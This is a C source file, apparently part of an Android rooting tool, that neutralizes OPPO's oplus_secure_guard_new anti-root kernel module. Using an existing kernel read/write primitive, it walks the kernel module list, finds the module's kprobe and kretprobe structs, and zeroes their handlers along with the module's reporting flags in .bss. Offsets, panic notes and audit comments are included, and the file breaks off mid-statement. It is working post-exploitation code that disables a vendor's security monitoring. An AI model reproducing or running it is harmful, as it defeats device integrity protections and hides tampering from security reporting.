/*
 * secureguard.c — neutralize the OPPO oplus_secure_guard_new anti-root module
 *
 * REWRITTEN (run166+): the previous version scanned [text+0x3000, text+0x12000)
 * linearly for 4 hardcoded handler addresses. That died twice:
 *   1. run162/165 panics — the module's regions are SEPARATE module_alloc()
 *      vmalloc allocations (move_module allocates per mem[] type) with
 *      unmapped GUARD PAGES between them; a linear scan walks into a guard
 *      page -> configfs read of an unmapped page -> oops -> panic_on_oops.
 *   2. The handler "fixed offsets" (0x528/0x2040/...) came from an older .ko
 *      revision: current symtab has +0x1e0 deltas (oplus_report_execveat@0x348
 *      etc.) and the Ghidra numbers are a third revision (0x880 off).
 *
 * New design — no symbol offsets at all, everything structural:
 *   a) Walk the kernel modules list (kaslr_base+0x219d018) to find the
 *      `struct module` (name @ +0x18, list @ +0x08 — verified live run161-165).
 *   b) Read the struct module's mem[] array (anchor mod+0x1c0, empirically
 *      observed page-aligned mem[0].base there in run162/164/165; stride 0x48
 *      = base(8)+size(4)+pad(4)+mod_tree_node(0x38); validated at runtime and
 *      fallbacks {0x180,0x200,0x1a0} tried if the primary fails validation).
 *   c) Scan ONLY the MOD_DATA region (kprobe/kretprobe structs live in .data).
 *      Detect the 21 structs structurally:
 *        - kp.addr (+0x28) must point into the kernel image text span
 *          (all hooks target vmlinux symbols: __arm64_sys_set*uid/gid,
 *          do_execveat_common, futex, ppoll, ..., sel_write_load, cpuinfo).
 *        - symbol_name (+0x30) in {0} U module regions; offset (+0x38) == 0.
 *        - pre_handler (+0x40):
 *            * module text  -> plain kprobe: zero pre (+0x40) & post (+0x48)
 *            * kernel image -> kretprobe (pre_handler_kretprobe is installed
 *              by register_kretprobe): zero pre (kills return-address hijack
 *              entirely), plus handler (+0x80) and entry_handler (+0x88).
 *      All of these are NULL-checked by the kernel before call
 *      (arm64 kprobe_breakpoint_handler: !p->pre_handler || ...;
 *       __kretprobe_trampoline_handler: if (rp && rp->handler);
 *       pre_handler_kretprobe: if (rp->entry_handler && ...)) — verified
 *      against kernel-source/, so zeroing can never fault.
 *   d) Zero the report state in .bss (first section of the data region):
 *      keventupload_flag @ data+0x0, kevent_pid @ data+0x4,
 *      oplus_harden_init_succeed @ data+0x74 — gated on a content check
 *      (harden_init_succeed reads 1) so a .ko revision drift can't make us
 *      scribble on .data.
 */

#include "common.h"

/* Secureguard module (out-of-tree, /vendor_dlkm/lib/modules/) */
#define SECUREGUARD_MOD_NAME "oplus_secure_guard_new"

/* struct module offsets (6.6 android15, CONFIG_MODULES_TREE_LOOKUP=y):
 * state@0, list@0x08, name[56]@0x18 (kernel-source/include/linux/module.h,
 * verified live run161-165). */
#define MOD_LIST_OFF 0x08
#define MOD_NAME_OFF 0x18
#define MOD_NAME_LEN 56

/* The `modules` list head (kernel image .data) — verified against live
 * kallsyms: modules @ kaslr_base(_text)+0x219d018. */
#define MODULES_LIST_OFF 0x0219d018ULL

/* struct module mem[] (live BTF, /sys/kernel/btf/vmlinux pull 2026-08-17):
 *   struct module_memory { void *base; unsigned int size;
 *     struct mod_tree_node mtn; }  = 8+4+4+0x38 = 0x48 stride
 *   (latch_tree_node is 0x30 in the compiled kernel, not 0x38)
 *   mem[] is ____cacheline_aligned right after int (*init)(void) — BTF puts
 *   it at struct-module offset 0x1c0 (also empirically observed run162/164/165:
 *   page-aligned kernel ptr at mod+0x1c0 = mem[0].base). Sanity: 7×0x48 =
 *   0x1f8, and 0x1c0+0x1f8 = 0x3b8 = BTF offset of mod_arch_specific.arch. */
#define MOD_MEM_OFF_PRIMARY 0x1c0
static const uint64_t sg_mem_off_fallbacks[] = {0x180, 0x200, 0x1a0};
#define SG_N_MEM_FALLBACKS \
  (sizeof(sg_mem_off_fallbacks) / sizeof(sg_mem_off_fallbacks[0]))
#define MOD_MEM_STRIDE 0x48
#define MOD_MEM_NUM_TYPES 7
#define MOD_TEXT 0
#define MOD_DATA 1
#define MOD_RODATA 2
#define MOD_RO_AFTER_INIT 3

/* struct kprobe (arm64 6.6: hlist(16) list(16) nmissed(8) addr(8)@0x28
 * symbol_name(8)@0x30 offset(u32)@0x38 pre_handler(8)@0x40 post_handler(8)@0x48
 * opcode(4) ainsn(32) flags(4) -> size 0x80).
 * struct kretprobe = kp + handler@0x80, entry_handler@0x88 (size 0xB0 —
 * matches the .ko symtab: every *_kretprobe object is 176 bytes). */
#define KPROBE_ADDR_OFF 0x28
#define KPROBE_SYM_OFF 0x30
#define KPROBE_OFFSET_OFF 0x38
#define KPROBE_PRE_OFF 0x40
#define KPROBE_POST_OFF 0x48
#define KRETPROBE_HANDLER_OFF 0x80
#define KRETPROBE_ENTRY_OFF 0x88

/* Kernel image span for addr-field / kretprobe-pre classification.
 * SG_KIMAGE_SPAN now lives in common.h (shared with root.c, AUDIT C-4). */

/* .bss state offsets within the MOD_DATA region. The current .ko places
 * .bss (file 0x5f28, 0x75 bytes) as the FIRST section of the data region
 * (layout_sections places SHF_ALLOC|SHF_WRITE sections in section-index
 * order: .bss=21 before .data=22 before .exit.data=31 before
 * .gnu.linkonce.this_module=35). Symbol table (current .ko):
 *   oplus_security_keventupload_flag @ .bss+0x0
 *   kevent_pid                       @ .bss+0x4
 *   oplus_harden_init_succeed        @ .bss+0x74 */
#define SG_BSS_FLAG_OFF 0x00
#define SG_BSS_PID_OFF 0x04
#define SG_BSS_INIT_OK_OFF 0x74

/* configfs single-read maximum (~2700 bytes, empirically verified run165;
 * the 4096-0x55c=0xA9C≈2716 math in the handoff is an approximation).
 * MUST be divisible by 8: the scan probes 8-aligned structs from the chunk
 * base; a non-multiple-of-8 chunk size (2700 % 8 == 4) makes odd chunks
 * scan at +4 misalignment and silently MISS any kprobe/kretprobe struct
 * that lands there (audit 2026-08-18). 2696 = 0xA88 is 8-aligned and still
 * under the configfs cap. */
#define SG_CHUNK 2696

/* Largest struct we detect (kretprobe = 0xB0). A struct that starts within
 * the last 0x88 bytes of a chunk is not fully contained in it, so scanning
 * must overlap by that much.
 *
 * AUDIT H-2 (2026-12-05): the loop used to advance by the FULL SG_CHUNK while
 * only examining `off + 0x90 <= n`, so every struct starting in the final
 * 0x88 bytes of a chunk was never looked at — a deterministic ~5% blind spot
 * (and one of the reasons run runs reported differing kretprobe counts). */
#define SG_STRUCT_MAX 0x90
#define SG_CHUNK_STEP (SG_CHUNK - SG_STRUCT_MAX)

/* Minimum number of handler pointers that must be verifiably zeroed for the
 * neutralization to count as successful.
 *
 * AUDIT H-1 (2026-12-05): the current .ko exposes 21 registered
 * kprobe/kretprobe structs which accounted for 39 handler pointers on the
 * audited build. Requiring >= this floor means a partial scan (offset drift,
 * a read failure, chunk-boundary miss) is reported as INCOMPLETE instead of
 * 成功. It is deliberately below 39 so a future .ko with fewer hooks is not a
 * spurious failure; the exact count is logged either way.
 * Override with GHOSTLOCK_SG_MIN_ZEROED for a different .ko revision. */
#define SG_EXPECTED_MIN_ZEROED 21

/* AUDIT R42: minimum matched kprobe+kretprobe struct count for success. */
#define SG_EXPECTED_MIN_STRUCTS 21

// AUDIT R42: backup file for original pointers/values before zeroing.
#define SG_BACKUP_PATH "/data/local/tmp/ghostlock_sg_backup.txt"
#define SG_BACKUP_MAX 160

struct sg_backup_entry {
  uint64_t addr;
  uint64_t orig;
  char label[32];
  int is_bss;
};

static struct sg_backup_entry sg_backup[SG_BACKUP_MAX];
static int sg_backup_count;
static int sg_backup_dropped;

struct sg_regions {
  uint64_t text_base;
  uint32_t text_size;
  uint64_t data_base;
  uint32_t data_size;
  uint64_t rodata_base;
  uint32_t rodata_size;
  int valid;
};

/* Find the module struct address via the kernel modules list walk.
 * ColorOS masks /proc/modules AND /proc/kallsyms addresses even for root
 * (observed live: all zero), so this in-kernel walk is the only route.
 * The struct module lives in the module's own data region (vmalloc-class,
 * NOT slab) — configfs reads are safe there (verified run161-165). */
static uint64_t sg_find_module_struct(int fd, const char *name) {
  if (!kaslr_done) {
    return 0;
  }
  uintptr_t head = kaslr_base + MODULES_LIST_OFF;
  uintptr_t cur = kernel_read64(fd, head);
  if (!cur || !is_kernel_ptr(cur)) {
    pr_warning("sg: modules head.next=%016zx bad\n", (size_t)cur);
    fsync(STDERR_FILENO);
    return 0;
  }
  for (int i = 0; i < 512 && cur && cur != head; i++) {
    uintptr_t mod = cur - MOD_LIST_OFF;
    char modname[MOD_NAME_LEN + 1];
    memset(modname, 0, sizeof(modname));
    if (kernel_read_data(fd, mod + MOD_NAME_OFF, modname, MOD_NAME_LEN) ==
        (ssize_t)MOD_NAME_LEN) {
      if (strcmp(modname, name) == 0) {
        pr_info("sg: module %s struct @ %016zx\n", name, (size_t)mod);
        fsync(STDERR_FILENO);
        return mod;
      }
    }
    cur = kernel_read64(fd, cur);
    if (!cur || !is_kernel_ptr(cur)) {
      break;
    }
  }
  pr_warning("sg: module %s not found in module list\n", name);
  fsync(STDERR_FILENO);
  return 0;
}

/* Validate a raw mem[] readout: every non-NULL entry must be a page-aligned
 * kernel pointer with a page-multiple, sane size; MOD_TEXT and MOD_DATA must
 * both be present and non-zero. Init regions (4..6) are freed after load and
 * read as NULL. */
static int sg_mem_entries_valid(const uint64_t bases[MOD_MEM_NUM_TYPES],
                                const uint32_t sizes[MOD_MEM_NUM_TYPES],
                                uint64_t mod) {
  for (int i = 0; i < MOD_MEM_NUM_TYPES; i++) {
    if (bases[i] == 0 && sizes[i] == 0) {
      continue; /* freed init region — fine */
    }
    if (!is_kernel_ptr(bases[i]) || (bases[i] & 0xfff) != 0) {
      return 0;
    }
    if (sizes[i] < 0x1000 || sizes[i] > 0x1000000 || (sizes[i] & 0xfff) != 0) {
      return 0;
    }
  }
  if (!bases[MOD_TEXT] || !sizes[MOD_TEXT] || !bases[MOD_DATA] ||
      !sizes[MOD_DATA]) {
    return 0;
  }
  // AUDIT R42: text and data must be distinct mappings and struct module
  // itself must live inside MOD_DATA [data_base, data_base+data_size).
  if (bases[MOD_TEXT] == bases[MOD_DATA]) {
    return 0;
  }
  uint64_t data_end = bases[MOD_DATA] + (uint64_t)sizes[MOD_DATA];
  if (data_end < bases[MOD_DATA] || mod < bases[MOD_DATA] || mod >= data_end) {
    return 0;
  }
  return 1;
}

/* Read the module's mem[] at a candidate offset; return 1 if it validates. */
static int sg_try_read_mem(int fd, uint64_t mod, uint64_t mem_off,
                           struct sg_regions *out) {
  uint64_t bases[MOD_MEM_NUM_TYPES];
  uint32_t sizes[MOD_MEM_NUM_TYPES];
  // AUDIT R42: use kernel_read_data and require exact 8-byte reads.
  for (int i = 0; i < MOD_MEM_NUM_TYPES; i++) {
    uint64_t bval = 0;
    uint64_t sval = 0;
    uintptr_t addr = (uintptr_t)(mod + mem_off + (uint64_t)i * MOD_MEM_STRIDE);
    if (kernel_read_data(fd, addr, &bval, 8) != 8 ||
        kernel_read_data(fd, addr + 8, &sval, 8) != 8) {
      pr_warning("sg: mem[%d] kernel_read_data failed at off=0x%llx "
                 "(errno=%d)\n", i, (unsigned long long)mem_off, errno);
      return 0;
    }
    bases[i] = bval;
    sizes[i] = (uint32_t)sval;
  }
  if (!sg_mem_entries_valid(bases, sizes, mod)) {
    pr_warning("sg: mem[] @ off=0x%llx FAILED validation:\n",
               (unsigned long long)mem_off);
    for (int i = 0; i < MOD_MEM_NUM_TYPES; i++) {
      pr_warning("sg:   mem[%d] base=%016llx size=0x%x\n", i,
                 (unsigned long long)bases[i], sizes[i]);
    }
    fsync(STDERR_FILENO);
    return 0;
  }
  out->text_base = bases[MOD_TEXT];
  out->text_size = sizes[MOD_TEXT];
  out->data_base = bases[MOD_DATA];
  out->data_size = sizes[MOD_DATA];
  out->rodata_base = bases[MOD_RODATA];
  out->rodata_size = sizes[MOD_RODATA];
  out->valid = 1;
  return 1;
}

static int sg_ptr_in_region(uint64_t v, uint64_t base, uint32_t size) {
  return base != 0 && v >= base && v < base + size;
}

static int sg_ptr_in_module_regions(const struct sg_regions *r, uint64_t v) {
  if (v == 0) {
    return 0;
  }
  return sg_ptr_in_region(v, r->text_base, r->text_size) ||
         sg_ptr_in_region(v, r->data_base, r->data_size) ||
         sg_ptr_in_region(v, r->rodata_base, r->rodata_size);
}

static int sg_ptr_in_kimage(uint64_t v) {
  return kaslr_done && v >= kaslr_base && v < kaslr_base + SG_KIMAGE_SPAN;
}

// AUDIT R42: module TEXT only (never data/rodata) for executable callbacks.
static int sg_ptr_in_module_text(const struct sg_regions *r, uint64_t v) {
  return sg_ptr_in_region(v, r->text_base, r->text_size);
}

// AUDIT R42: record original slot value in static array AND flush to backup
// file BEFORE the corresponding zero-write happens. File write errors never
// affect control flow.
static void sg_backup_flush_file(void) {
  int fd = open(SG_BACKUP_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_NOFOLLOW | O_CLOEXEC, 0644);
  if (fd < 0) {
    return; /* write failure does not affect neutralization flow */
  }
  for (int i = 0; i < sg_backup_count; i++) {
    char line[128];
    int n = snprintf(line, sizeof(line), "0x%016llx 0x%016llx %s\n",
                     (unsigned long long)sg_backup[i].addr,
                     (unsigned long long)sg_backup[i].orig, sg_backup[i].label);
    if (n <= 0) {
      continue;
    }
    size_t len = (size_t)n < sizeof(line) ? (size_t)n : sizeof(line) - 1;
    size_t off = 0;
    while (off < len) {
      ssize_t w = write(fd, line + off, len - off);
      if (w < 0 && errno == EINTR) {
        continue;
      }
      if (w <= 0) {
        break;
      }
      off += (size_t)w;
    }
  }
  close(fd);
}

static void sg_backup_record(uint64_t addr, uint64_t orig, const char *what,
                             int is_bss) {
  for (int i = 0; i < sg_backup_count; i++) {
    if (sg_backup[i].addr == addr) {
      return; /* already backed up original value */
    }
  }
  if (sg_backup_count >= SG_BACKUP_MAX) {
    sg_backup_dropped++;
    return;
  }
  struct sg_backup_entry *e = &sg_backup[sg_backup_count++];
  e->addr = addr;
  e->orig = orig;
  e->is_bss = is_bss;
  snprintf(e->label, sizeof(e->label), "%s", what);
  sg_backup_flush_file();
}

/* GHOSTLOCK_SG_DRYRUN=1: detect + log everything but write NOTHING (used to
 * bisect whether the zeroing itself causes side effects). */
static int sg_dryrun(void) {
  char *d = getenv("GHOSTLOCK_SG_DRYRUN");
  return d && d[0] == '1';
}

/* Write a 64-bit zero via configfs, verify with a read-back, and log.
 * Returns 1 only when the write AND the read-back confirm the slot is now
 * zero (audit 2026-08-18: pwrite success alone does not prove the write
 * landed — the bin_buffer could have silently failed to retarget). */
static int sg_zero64(int fd, uint64_t addr, uint64_t was, const char *what) {
  // AUDIT R42: back up original pointer BEFORE any zero write.
  sg_backup_record(addr, was, what, 0);
  if (sg_dryrun()) {
    pr_info("sg: [DRYRUN] would zero %-14s @ %016llx (was %016llx)\n", what,
            (unsigned long long)addr, (unsigned long long)was);
    fsync(STDERR_FILENO);
    return 0;
  }
  uint64_t zero = 0;
  if (kernel_write_data(fd, (uintptr_t)addr, &zero, sizeof(zero)) !=
      (ssize_t)sizeof(zero)) {
    pr_warning("sg: FAILED to zero %s @ %016llx\n", what,
               (unsigned long long)addr);
    fsync(STDERR_FILENO);
    return 0;
  }
  if (kernel_read64(fd, addr) != 0) {
    pr_warning("sg: zeroed %-20s @ %016llx (was %016llx) but read-back "
               "nonzero\n",
               what, (unsigned long long)addr, (unsigned long long)was);
    fsync(STDERR_FILENO);
    return 0;
  }
  pr_success("sg: zeroed %-20s @ %016llx (was %016llx)\n", what,
             (unsigned long long)addr, (unsigned long long)was);
  fsync(STDERR_FILENO);
  return 1;
}

/*
 * Scan the MOD_DATA region for the 21 kprobe/kretprobe structs and zero
 * their handlers. Returns number of handler pointers zeroed.
 */
static int sg_scan_and_zero_handlers(int fd, const struct sg_regions *r,
                                     int *out_n_structs,
                                     int *out_failed_chunks) {
  unsigned char buf[SG_CHUNK];
  int n_zeroed = 0;
  int n_kprobe = 0;
  int n_kretprobe = 0;
  int failed_chunks = 0;

  pr_info("sg: scanning data region %016llx..%016llx (%u bytes)\n",
          (unsigned long long)r->data_base,
          (unsigned long long)(r->data_base + r->data_size), r->data_size);
  fsync(STDERR_FILENO);

  for (uint64_t chunk = r->data_base; chunk < r->data_base + r->data_size;
       chunk += SG_CHUNK_STEP) {
    /* CLAMP the last chunk to the region end — run167 panicked when the
     * final 2700-byte read ran 0x464 bytes past data+size into the
     * unmapped guard page. */
    size_t want = SG_CHUNK;
    uint64_t region_end = r->data_base + r->data_size;
    if (chunk + (uint64_t)want > region_end) {
      want = (size_t)(region_end - chunk);
    }
    ssize_t n = kernel_read_data(fd, (uintptr_t)chunk, buf, want);
    if (n != (ssize_t)want) {
      // AUDIT R42: count short/failed chunk reads; success requires zero.
      failed_chunks++;
      pr_warning("sg: data chunk read @ %016llx failed n=%zd want=%zu "
                 "(failed_chunks=%d)\n",
                 (unsigned long long)chunk, n, want, failed_chunks);
      fsync(STDERR_FILENO);
      if (n <= 0) {
        continue;
      }
    }
    for (ssize_t off = 0; off + 0x90 <= n; off += 8) {
      uint64_t p = chunk + (uint64_t)off;
      uint64_t addr, sym, pre, post;
      uint32_t koff;
      memcpy(&addr, buf + off + KPROBE_ADDR_OFF, 8);
      memcpy(&sym, buf + off + KPROBE_SYM_OFF, 8);
      memcpy(&koff, buf + off + KPROBE_OFFSET_OFF, 4);
      memcpy(&pre, buf + off + KPROBE_PRE_OFF, 8);
      memcpy(&post, buf + off + KPROBE_POST_OFF, 8);

      /* kp.addr must point into the kernel image text span; the oplus
       * probes hook vmlinux symbols only (syscalls, do_execveat_common,
       * futex, ppoll, ..., sel_write_load, cpuinfo_open). */
      if (!sg_ptr_in_kimage(addr)) {
        continue;
      }
      /* symbol_name: NULL or a pointer into this module (func_name_*
       * strings live in .data). */
      if (sym != 0 && !sg_ptr_in_module_regions(r, sym)) {
        continue;
      }
      /* offset: registered on symbol entry → 0 */
      if (koff != 0) {
        continue;
      }

      if (sg_ptr_in_module_text(r, pre)) {
        /* Plain kprobe (8 × set*uid/set*gid syscalls): pre_handler is a
         * module function (handler_pre / oplus_root_check_pre_handler...).
         * NULL pre/post are skipped by the kernel handler — safe to zero. */
        if (pre != 0) {
          n_zeroed += sg_zero64(fd, p + KPROBE_PRE_OFF, pre, "kprobe.pre");
        }
        // AUDIT R42: post handler must point into module text.
        if (post != 0 && sg_ptr_in_module_text(r, post)) {
          n_zeroed += sg_zero64(fd, p + KPROBE_POST_OFF, post, "kprobe.post");
        }
        n_kprobe++;
      } else if (sg_ptr_in_kimage(pre)) {
        /* Kretprobe: register_kretprobe overwrote kp.pre_handler with the
         * kernel's pre_handler_kretprobe (kernel image text). Zeroing it
         * stops the return-address hijack entirely — the trampoline never
         * engages, so handler/entry_handler are never called. They are also
         * NULL-checked in-kernel, so zero them too for belt and braces. */
        if (pre != 0) {
          n_zeroed += sg_zero64(fd, p + KPROBE_PRE_OFF, pre, "kretprobe.pre");
        }
        uint64_t handler, entry;
        memcpy(&handler, buf + off + KRETPROBE_HANDLER_OFF, 8);
        memcpy(&entry, buf + off + KRETPROBE_ENTRY_OFF, 8);
        // AUDIT R42: handler/entry callbacks must point into module text.
        if (handler != 0 && sg_ptr_in_module_text(r, handler)) {
          n_zeroed +=
              sg_zero64(fd, p + KRETPROBE_HANDLER_OFF, handler,
                        "kretprobe.handler");
        }
        if (entry != 0 && sg_ptr_in_module_text(r, entry)) {
          n_zeroed +=
              sg_zero64(fd, p + KRETPROBE_ENTRY_OFF, entry, "kretprobe.entry");
        }
        n_kretprobe++;
      } else {
        /* Not a registered kprobe/kretprobe per addr/pre. But the struct
         * may still be an UNREGISTERED kretprobe (registration failed at
         * init — e.g. capset/futex/ppoll/... — leaving addr=pre=0 with
         * handler/entry set statically). Zero those too so any late
         * (re-)registration is inert; handlers are NULL-checked in-kernel.
         *
         * AUDIT H-3 (2026-12-05): this branch used to fire on ANY 8-aligned
         * offset where pre==0 and handler/entry merely *looked* like module
         * text pointers. A plain {fn,fn} pair in the module's .data could be
         * misread as a kretprobe and its pointers zeroed, killing a
         * legitimate handler. Require the complete unregistered shape:
         * addr/symbol_name/offset/pre/post all zero, and BOTH handler and
         * entry inside module text. */
        uint64_t handler, entry;
        memcpy(&handler, buf + off + KRETPROBE_HANDLER_OFF, 8);
        memcpy(&entry, buf + off + KRETPROBE_ENTRY_OFF, 8);
        if (addr == 0 && sym == 0 && koff == 0 && pre == 0 && post == 0 &&
            sg_ptr_in_module_text(r, handler) &&
            sg_ptr_in_module_text(r, entry)) {
          pr_info("sg: unregistered kretprobe @ %016llx addr=%016llx "
                  "handler=%016llx entry=%016llx\n",
                  (unsigned long long)p, (unsigned long long)addr,
                  (unsigned long long)handler, (unsigned long long)entry);
          fsync(STDERR_FILENO);
          if (handler != 0 && sg_ptr_in_region(handler, r->text_base,
                                                r->text_size)) {
            n_zeroed +=
                sg_zero64(fd, p + KRETPROBE_HANDLER_OFF, handler,
                          "kretprobe.handler");
          }
          if (entry != 0 &&
              sg_ptr_in_region(entry, r->text_base, r->text_size)) {
            n_zeroed +=
                sg_zero64(fd, p + KRETPROBE_ENTRY_OFF, entry,
                          "kretprobe.entry");
          }
          n_kretprobe++;
        }
      }
    }
  }
  /*
   * AUDIT H-1 (2026-12-05): the requirement is that ALL handler pointers are
   * cleared (the file header says 39 for the current .ko). Reporting success
   * on `zeroed > 0` is exactly the "weak signal" failure this project has
   * paid for repeatedly: one surviving kretprobe is enough to kill the root
   * process later, yet the operator sees 【6/7 成功】.
   *
   * Report the real count and require a plausible minimum. Any hook left
   * alive is logged loudly.
   */
  if (n_zeroed == 0) {
    pr_warning("sg: found kprobes=%d kretprobes=%d, zeroed 0 — structural "
               "scan matched nothing (offset drift?)\n",
               n_kprobe, n_kretprobe);
  } else if (n_zeroed < SG_EXPECTED_MIN_ZEROED) {
    pr_warning("sg: INCOMPLETE — found kprobes=%d kretprobes=%d but zeroed "
               "only %d (expected >=%d); some anti-root hooks are STILL "
               "ACTIVE\n",
               n_kprobe, n_kretprobe, n_zeroed, SG_EXPECTED_MIN_ZEROED);
  } else {
    pr_warning("sg: found kprobes=%d kretprobes=%d, zeroed %d handler pointers\n",
               n_kprobe, n_kretprobe, n_zeroed);
  }
  fsync(STDERR_FILENO);
  if (out_n_structs) {
    *out_n_structs = n_kprobe + n_kretprobe;
  }
  if (out_failed_chunks) {
    *out_failed_chunks = failed_chunks;
  }
  return n_zeroed;
}

/* Zero the .bss reporting state. Gated on a content check: the current .ko
 * places harden_init_succeed == 1 at data+0x74 after module init.
 * AUDIT R42: returns 1 only when all report-state fields verified zero.
 */
static int sg_zero_report_state(int fd, const struct sg_regions *r) {
  /* A/B gate for the swordfish-contract hypothesis (audit 2026-08-18):
   * GHOSTLOCK_SG_KEEP_REPORT=1 keeps reporting state intentionally. */
  {
    char *keep = getenv("GHOSTLOCK_SG_KEEP_REPORT");
    if (keep && keep[0] == '1') {
      pr_warning("sg: GHOSTLOCK_SG_KEEP_REPORT=1 — keeping kevent report "
                 "state (handlers still zeroed)\n");
      fsync(STDERR_FILENO);
      return 1;
    }
  }
  uint64_t init_ok = kernel_read64(fd, r->data_base + SG_BSS_INIT_OK_OFF);
  pr_warning("sg: harden_init_succeed @ %016llx reads 0x%016llx%s\n",
             (unsigned long long)(r->data_base + SG_BSS_INIT_OK_OFF),
             (unsigned long long)init_ok,
             (init_ok & 0xff) == 1 ? " (layout confirmed)" : "");
  fsync(STDERR_FILENO);
  if ((init_ok & 0xff) != 1) {
    pr_warning("sg: .bss layout check failed — skipping report-state zeroing "
               "(handlers already neutralized)\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  if (sg_dryrun()) {
    pr_info("sg: [DRYRUN] would zero keventupload_flag/kevent_pid/"
            "harden_init_succeed in .bss\n");
    fsync(STDERR_FILENO);
    return 1;
  }

  // AUDIT R42: back up original .bss values before zeroing them too.
  uint32_t orig_flag = 0, orig_pid = 0;
  uint8_t orig_init = 0;
  if (kernel_read_data(fd, r->data_base + SG_BSS_FLAG_OFF, &orig_flag, 4) == 4) {
    sg_backup_record(r->data_base + SG_BSS_FLAG_OFF, (uint64_t)orig_flag,
                     "bss.kevent_flag", 1);
  }
  if (kernel_read_data(fd, r->data_base + SG_BSS_PID_OFF, &orig_pid, 4) == 4) {
    sg_backup_record(r->data_base + SG_BSS_PID_OFF, (uint64_t)orig_pid,
                     "bss.kevent_pid", 1);
  }
  if (kernel_read_data(fd, r->data_base + SG_BSS_INIT_OK_OFF, &orig_init, 1) == 1) {
    sg_backup_record(r->data_base + SG_BSS_INIT_OK_OFF, (uint64_t)orig_init,
                     "bss.harden_init_ok", 1);
  }

  int ok_flag = 0;
  int ok_pid = 0;
  int ok_init = 0;
  uint32_t z32 = 0;
  uint32_t chk32 = 0xffffffffu;
  if (kernel_write_data(fd, r->data_base + SG_BSS_FLAG_OFF, &z32, 4) == 4) {
    chk32 = 0xffffffffu;
    if (kernel_read_data(fd, r->data_base + SG_BSS_FLAG_OFF, &chk32, 4) == 4 &&
        chk32 == 0) {
      ok_flag = 1;
      pr_success("sg: zeroed keventupload_flag @ %016llx\n",
                 (unsigned long long)(r->data_base + SG_BSS_FLAG_OFF));
    } else {
      pr_warning("sg: keventupload_flag write did not land @ %016llx "
                 "(readback=%08x)\n",
                 (unsigned long long)(r->data_base + SG_BSS_FLAG_OFF), chk32);
    }
    fsync(STDERR_FILENO);
  } else {
    pr_warning("sg: keventupload_flag write FAILED @ %016llx\n",
               (unsigned long long)(r->data_base + SG_BSS_FLAG_OFF));
    fsync(STDERR_FILENO);
  }
  if (kernel_write_data(fd, r->data_base + SG_BSS_PID_OFF, &z32, 4) == 4) {
    chk32 = 0xffffffffu;
    if (kernel_read_data(fd, r->data_base + SG_BSS_PID_OFF, &chk32, 4) == 4 &&
        chk32 == 0) {
      ok_pid = 1;
      pr_success("sg: zeroed kevent_pid @ %016llx\n",
                 (unsigned long long)(r->data_base + SG_BSS_PID_OFF));
    } else {
      pr_warning("sg: kevent_pid write did not land @ %016llx (readback=%08x)\n",
                 (unsigned long long)(r->data_base + SG_BSS_PID_OFF), chk32);
    }
    fsync(STDERR_FILENO);
  } else {
    pr_warning("sg: kevent_pid write FAILED @ %016llx\n",
               (unsigned long long)(r->data_base + SG_BSS_PID_OFF));
    fsync(STDERR_FILENO);
  }
  uint8_t z8 = 0;
  uint8_t chk8 = 0xff;
  if (kernel_write_data(fd, r->data_base + SG_BSS_INIT_OK_OFF, &z8, 1) == 1) {
    if (kernel_read_data(fd, r->data_base + SG_BSS_INIT_OK_OFF, &chk8, 1) == 1 &&
        chk8 == 0) {
      ok_init = 1;
      pr_success("sg: zeroed harden_init_succeed @ %016llx\n",
                 (unsigned long long)(r->data_base + SG_BSS_INIT_OK_OFF));
    } else {
      pr_warning("sg: harden_init_succeed write did not land @ %016llx "
                 "(readback=%02x)\n",
                 (unsigned long long)(r->data_base + SG_BSS_INIT_OK_OFF), chk8);
    }
    fsync(STDERR_FILENO);
  } else {
    pr_warning("sg: harden_init_succeed write FAILED @ %016llx\n",
               (unsigned long long)(r->data_base + SG_BSS_INIT_OK_OFF));
    fsync(STDERR_FILENO);
  }
  // AUDIT R42: return verified success of all three report-state fields.
  return (ok_flag && ok_pid && ok_init) ? 1 : 0;
}

int neutralize_secureguard(int fd) {
  /* 1. Locate the struct module via the in-kernel modules list walk. */
  uint64_t mod = sg_find_module_struct(fd, SECUREGUARD_MOD_NAME);
  if (!mod) {
    pr_warning("sg: module %s not found via module-list walk\n",
               SECUREGUARD_MOD_NAME);
    fsync(STDERR_FILENO);
    return 0;
  }

  /* 2. Read mem[] — try the empirical anchor first, then fallbacks. */
  struct sg_regions r;
  memset(&r, 0, sizeof(r));
  if (!sg_try_read_mem(fd, mod, MOD_MEM_OFF_PRIMARY, &r)) {
    int ok = 0;
    for (size_t i = 0; i < SG_N_MEM_FALLBACKS; i++) {
      if (sg_try_read_mem(fd, mod, sg_mem_off_fallbacks[i], &r)) {
        pr_warning("sg: mem[] at primary 0x%x failed validation; fallback "
                   "0x%llx matched\n",
                   (int)MOD_MEM_OFF_PRIMARY,
                   (unsigned long long)sg_mem_off_fallbacks[i]);
        fsync(STDERR_FILENO);
        ok = 1;
        break;
      }
    }
    if (!ok) {
      pr_warning("sg: mem[] readout failed at all candidate offsets — "
                 "cannot bound the scan safely, giving up\n");
      fsync(STDERR_FILENO);
      return 0;
    }
  }
  pr_info("sg: %s regions: text=%016llx/%x data=%016llx/%x "
          "rodata=%016llx/%x\n",
          SECUREGUARD_MOD_NAME, (unsigned long long)r.text_base,
          r.text_size, (unsigned long long)r.data_base, r.data_size,
          (unsigned long long)r.rodata_base, r.rodata_size);
  fsync(STDERR_FILENO);

  /* 3. Structurally detect and zero the kprobe/kretprobe handlers. */
  int zeroed = 0;
  int n_structs = 0;
  int failed_chunks = 0;
  char *keep_handlers = getenv("GHOSTLOCK_SG_KEEP_HANDLERS");
  int skip_handlers = keep_handlers && keep_handlers[0] == '1';
  if (skip_handlers) {
    pr_warning("sg: GHOSTLOCK_SG_KEEP_HANDLERS=1 — preserving handler pointers "
               "(hooks cannot pass gate; .bss will NOT be written)\n");
    fsync(STDERR_FILENO);
  } else {
    zeroed = sg_scan_and_zero_handlers(fd, &r, &n_structs, &failed_chunks);
  }

  int expect = SG_EXPECTED_MIN_ZEROED;
  {
    char *e = getenv("GHOSTLOCK_SG_MIN_ZEROED");
    if (e && e[0]) {
      int v = atoi(e);
      if (v > 0) {
        expect = v;
      }
    }
  }

  // AUDIT R42: hook success requires complete scan + >=21 structs + zeroed floor.
  int hooks_ok = (!skip_handlers && failed_chunks == 0 &&
                  n_structs >= SG_EXPECTED_MIN_STRUCTS && zeroed >= expect);
  pr_warning("sg: hook zero summary: n_structs=%d (>= %d required) "
             "failed_chunks=%d zeroed=%d (>= %d required) hooks_ok=%d\n",
